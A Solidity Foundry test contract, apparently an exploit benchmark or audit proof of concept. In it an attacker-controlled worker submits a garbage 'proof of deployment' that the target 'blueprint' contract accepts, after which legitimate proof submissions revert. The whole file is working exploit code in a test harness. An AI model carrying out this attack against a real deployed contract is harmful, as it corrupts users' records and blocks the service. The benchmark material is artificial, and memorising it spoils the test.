// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(0xA11CE);
        address worker = makeAddr("worker");
        address victimUser = makeAddr("victimUser");

        _victim(victimUser);
        _attacker(worker);
        _protocol(address(blueprint));

        // probe before attack: a fresh legitimate proof submission must succeed
        bytes32 projA = bytes32("projA");
        vm.startPrank(victimUser);
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projA, "propA", "https://server");
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projA, reqA);
        vm.prank(worker);
        bool okBefore = tryProof(projA, reqA, "legitProofA");
        assertTrue(okBefore, "probe before failed");

        // victim signer creates a deployment request via the WithSig path
        bytes32 projB = bytes32("projB");
        bytes32 digest = blueprint.getRequestDeploymentDigest(projB, "propB", "https://server");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequestWithSig(projB, "propB", "https://server", sig);

        // attacker worker claims and submits an arbitrary garbage proof
        vm.startPrank(worker);
        blueprint.submitDeploymentRequest(projB, reqB);
        blueprint.submitProofOfDeployment(projB, reqB, "!!!NOT-A-VALID-PROOF-GARBAGE!!!");
        vm.stopPrank();

        // assert arbitrary proof was stored and status flipped
        assertEq(blueprint.getDeploymentProof(reqB), "!!!NOT-A-VALID-PROOF-GARBAGE!!!");
        (BlueprintCore.Status st,) = blueprint.requestDeploymentStatus(reqB);
        assertTrue(st == BlueprintCore.Status.GeneratedProof, "status not GeneratedProof");

        // probe after: fresh legitimate operation of the same kind must now revert
        bytes32 projC = bytes32("projC");
        vm.startPrank(victimUser);
        bytes32 reqC = blueprint.createProjectIDAndDeploymentRequest(projC, "propC", "https://server");
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projC, reqC);
        vm.prank(worker);
        bool okAfter = tryProof(projC, reqC, "legitProofC");
        assertFalse(okAfter, "fresh proof submission still succeeded");
    }

    function tryProof(bytes32 p, bytes32 r, string memory proof) internal returns (bool ok) {
        try blueprint.submitProofOfDeployment(p, r, proof) {
            ok = true;
        } catch {
            ok = false;
        }
    }
}
